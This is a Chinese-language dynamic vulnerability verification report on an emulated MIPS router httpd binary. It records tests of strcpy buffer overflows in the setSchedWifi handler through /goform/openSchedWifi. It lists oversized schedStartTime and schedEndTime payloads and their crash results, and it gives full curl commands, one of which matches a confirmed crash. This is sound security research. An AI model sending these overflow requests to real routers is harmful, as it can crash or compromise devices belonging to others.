# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 1 · `setSchedWifi` → strcpy[bof]

- 结论：**动态崩溃**
- 源：websGetVar(schedStartTime) · via `v14` · 端点 `openSchedWifi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `schedStartTime` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `schedStartTime` = `AAAAAAAAAAAAAA…（200B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/openSchedWifi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "schedStartTime=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

## 链 3 · `setSchedWifi` → strcpy[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(schedEndTime) · via `v13` · 端点 `openSchedWifi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `schedEndTime` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `schedEndTime` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `schedEndTime` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `schedEndTime` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `schedEndTime` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/openSchedWifi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "schedEndTime=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

